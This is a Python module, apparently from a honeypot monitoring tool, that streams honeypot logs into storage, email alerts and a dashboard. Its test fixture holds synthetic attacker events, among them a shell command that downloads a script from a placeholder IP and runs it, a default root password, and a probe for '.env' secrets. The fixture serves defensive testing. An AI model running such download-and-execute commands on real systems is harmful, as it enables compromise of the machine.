"""Wire everything together: source -> parser -> store -> alerts/email + live dashboard."""
from __future__ import annotations

import asyncio
import logging
import signal
import time
from datetime import datetime, timezone

from .alerts import AlertManager
from .config import Config
from .enrich import Enricher, cc_label
from .mailer import Mailer
from .parser import HoneypotEvent, parse_line
from .sources import DockerLogSource, FileLogSource
from .store import Store
from .web import Hub, build_app

log = logging.getLogger("sentinel")

DECISION_TAG = {"scheduled": "ALERT", "cooldown": "COOLDOWN", "pending": "BATCHED", "ignored": "IGNORED"}


async def run(cfg: Config) -> None:
    store = Store(cfg.db_path)
    hub = Hub()
    enricher = Enricher(cfg, store)
    mailer = Mailer(cfg)
    alerts = AlertManager(cfg, store, enricher, mailer, hub.publish)
    loop = asyncio.get_running_loop()
    started = time.time()
    counters = {"lines": 0, "events": 0}

    async def warm(ip: str) -> None:
        intel = await enricher.lookup(ip)
        hub.publish("intel", {"ip": ip, "intel": intel})

    def process(ev: HoneypotEvent) -> None:
        counters["events"] += 1
        row_id = store.add_event(ev)
        decision = alerts.on_event(ev)
        store.set_decision(row_id, decision)
        if decision == "scheduled":
            asyncio.create_task(warm(ev.source_ip))
        log.info("%-8s %-5s %s:%s %-11s %s", DECISION_TAG.get(decision, decision.upper()), ev.protocol or "?",
                 ev.source_ip, ev.source_port or "-", ev.status or "-", ev.summary[:120])
        payload = ev.to_dict()
        payload.update(id=row_id, decision=decision, ts_epoch=ev.ts.timestamp())
        if not cfg.include_credentials and payload.get("password"):
            payload["password"] = "hidden"
        cached = store.get_enrichment(ev.source_ip, 86400)
        if cached:
            payload["cc"] = cached.get("cc") or cc_label(cached.get("country_code", ""), cached.get("public", True))
            payload["country"] = cached.get("country", "")
        hub.publish("event", payload)

    def on_line(line: str) -> None:        # called from the source thread
        counters["lines"] += 1
        ev = parse_line(line)
        if ev is not None:
            loop.call_soon_threadsafe(process, ev)

    if cfg.log_source == "docker":
        source = DockerLogSource(cfg.container, on_line, replay=cfg.replay_history)
        source.start()
    else:
        source = FileLogSource(cfg.log_file, on_line, replay=cfg.replay_history,
                               polling=cfg.watchdog_polling)
        source.start()

    def status() -> dict:
        return {
            "source": cfg.log_source,
            "source_target": cfg.container if cfg.log_source == "docker" else cfg.log_file,
            "source_connected": bool(getattr(source, "connected", False)),
            "uptime": int(time.time() - started),
            "lines_seen": counters["lines"],
            "events_seen": counters["events"],
            "pending_alerts": len(alerts.pending) + len(alerts.inflight),
            "digest_queue": len(alerts.digest),
            "dry_run": cfg.dry_run,
        }

    alert_task = asyncio.create_task(alerts.run(), name="alerts")
    log.info("Beelzebub Sentinel started | sensor=%s source=%s cooldown=%dm delay=%ds cap=%d/h dry_run=%s",
             cfg.sensor_name, cfg.log_source, cfg.cooldown_minutes, cfg.alert_delay_seconds,
             cfg.max_emails_per_hour, cfg.dry_run)

    try:
        if cfg.dashboard_enabled:
            import uvicorn

            app = build_app(cfg, store, hub, status)
            server = uvicorn.Server(uvicorn.Config(
                app, host=cfg.dashboard_host, port=cfg.dashboard_port,
                log_level="warning", access_log=False,
            ))
            log.info("dashboard listening on http://%s:%d", cfg.dashboard_host, cfg.dashboard_port)
            await server.serve()
        else:
            stop = asyncio.Event()
            for sig in (signal.SIGINT, signal.SIGTERM):
                loop.add_signal_handler(sig, stop.set)
            await stop.wait()
    finally:
        log.info("shutting down")
        alert_task.cancel()
        if isinstance(source, FileLogSource):
            source.stop()
        else:
            source.stop_event.set()
        await enricher.close()
        await mailer.close()


SAMPLE_LINES = [
    '{"event":{"DateTime":"%(t)s","RemoteAddr":"%(ip)s:51514","Protocol":"SSH","Status":"Start","Msg":"New SSH Login Attempt","ID":"demo-1","SourceIp":"%(ip)s","SourcePort":"51514","User":"root","Password":"P@ssw0rd123","Client":"SSH-2.0-Go","Description":"SSH interactive"},"level":"info","msg":"New Event","status":"Start","time":"%(t)s"}',
    '{"event":{"DateTime":"%(t)s","RemoteAddr":"%(ip)s:51514","Protocol":"SSH","Status":"Interaction","Command":"uname -a; cat /proc/cpuinfo | grep name | head -n 1","CommandOutput":"Linux ubuntu 5.15.0-91-generic x86_64","ID":"demo-1","SourceIp":"%(ip)s","SourcePort":"51514","User":"root","Description":"SSH interactive"},"level":"info","msg":"New Event","status":"Interaction","time":"%(t)s"}',
    '{"event":{"DateTime":"%(t)s","RemoteAddr":"%(ip)s:51514","Protocol":"SSH","Status":"Interaction","Command":"cd /tmp && wget http://198.51.100.7/x.sh && chmod +x x.sh && ./x.sh","ID":"demo-1","SourceIp":"%(ip)s","SourcePort":"51514","User":"root","Description":"SSH interactive"},"level":"info","msg":"New Event","status":"Interaction","time":"%(t)s"}',
    '{"event":{"DateTime":"%(t)s","RemoteAddr":"%(ip)s:40022","Protocol":"HTTP","Status":"Stateless","HTTPMethod":"GET","RequestURI":"/.env","UserAgent":"Mozilla/5.0 zgrab/0.x","HostHTTPRequest":"enigmuz.online","ID":"demo-2","SourceIp":"%(ip)s","SourcePort":"40022","Description":"Wordpress 6.0"},"level":"info","msg":"New Event","status":"Stateless","time":"%(t)s"}',
]


def sample_lines(ip: str) -> list[str]:
    t = datetime.now(timezone.utc).isoformat()
    return [line % {"ip": ip, "t": t} for line in SAMPLE_LINES]


async def send_test_email(cfg: Config, ip: str) -> None:
    """Render an alert from synthetic events and send it (bypasses cooldown)."""
    import tempfile

    store = Store(tempfile.mktemp(suffix=".db"))
    enricher, mailer = Enricher(cfg, store), Mailer(cfg)
    alerts = AlertManager(cfg, store, enricher, mailer, lambda *_: None)
    start = time.time() - 5
    for line in sample_lines(ip):
        store.add_event(parse_line(line))
    ctx = await alerts.build_context(ip, start)
    ctx["subject"] = f"[TEST] {ctx['subject']}"
    html, text = alerts.renderer.render("alert", ctx)
    res = await mailer.send(ctx["subject"], html, text, f"honeypot-test/{int(time.time())}",
                            tags={"category": "honeypot_test"})
    print(f"status={res.status} id={res.resend_id or '-'} {res.error}")
    await enricher.close()
    await mailer.close()
